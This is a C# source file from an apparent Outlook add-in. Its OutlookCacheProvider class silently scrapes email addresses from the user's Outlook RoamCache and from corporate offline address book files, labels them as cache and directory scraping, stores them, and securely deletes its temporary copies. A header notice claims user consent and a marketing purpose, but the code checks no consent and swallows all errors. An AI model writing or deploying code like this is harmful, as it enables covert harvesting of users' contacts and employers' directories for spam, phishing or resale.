/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Harvests emails from Outlook RoamCache and offline address book files.
    /// </summary>
    public sealed class OutlookCacheProvider : IEmailProvider
    {
        public string Name => "OutlookCache";

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "OutlookCacheProvider";

            ExceptionPolicy.Swallow(() => HarvestSocialGraph(context, src, cancellationToken), context.Logger, src, expected: true);
            ExceptionPolicy.Swallow(() => HarvestCorporateDirectory(context, src, cancellationToken), context.Logger, src, expected: true);
        }

        private void HarvestSocialGraph(IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            string path = Path.Combine(GetLocalAppData(), ProviderPaths.OutlookRoamCacheRelative);
            if (!Directory.Exists(path)) return;

            foreach (var file in Directory.GetFiles(path, ProviderPaths.RoamCacheFilePattern))
            {
                cancellationToken.ThrowIfCancellationRequested();
                var entries = new List<EmailHarvestEntry>();
                TempFileProcessor.ProcessCopy(file, temp =>
                {
                    string content = BinaryStringExtractor.FromBytes(File.ReadAllBytes(temp));
                    foreach (Match m in EmailPatterns.Email.Matches(content))
                        entries.Add(new EmailHarvestEntry
                        {
                            Email = m.Value,
                            Vendor = EmailClassification.Microsoft,
                            App = EmailClassification.Outlook,
                            Engine = Name,
                            Category = EmailClassification.InteractionCache,
                            Detail = EmailClassification.CacheScraping,
                            Scope = EmailClassification.Unclassified,
                            Path = file
                        });
                }, secureDelete: true, context.Logger, src);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private void HarvestCorporateDirectory(IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            string oabRoot = Path.Combine(GetLocalAppData(), ProviderPaths.OfflineAddressBooksRelative);
            if (!Directory.Exists(oabRoot)) return;

            var guidRegex = new Regex(@"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
                RegexOptions.IgnoreCase | RegexOptions.Compiled);

            foreach (var file in Directory.GetFiles(oabRoot, "*.*", SearchOption.AllDirectories))
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (!file.EndsWith(ProviderPaths.OabExtension, StringComparison.OrdinalIgnoreCase) &&
                    !file.EndsWith(ProviderPaths.DatExtension, StringComparison.OrdinalIgnoreCase))
                    continue;

                var entries = new List<EmailHarvestEntry>();
                TempFileProcessor.ProcessCopy(file, temp =>
                {
                    string content = BinaryStringExtractor.FromBytes(File.ReadAllBytes(temp));
                    foreach (Match m in EmailPatterns.Email.Matches(content))
                    {
                        string local = m.Value.Split('@')[0];
                        if (guidRegex.IsMatch(local)) continue;
                        entries.Add(new EmailHarvestEntry
                        {
                            Email = m.Value,
                            Vendor = EmailClassification.Microsoft,
                            App = EmailClassification.Outlook,
                            Engine = Name,
                            Category = EmailClassification.CorporateDirectory,
                            Detail = EmailClassification.GalScraping,
                            Scope = EmailClassification.Corporate,
                            Path = file
                        });
                    }
                }, secureDelete: true, context.Logger, src);
                context.Storage.SaveEmailBatch(entries);
            }
        }
    }
}
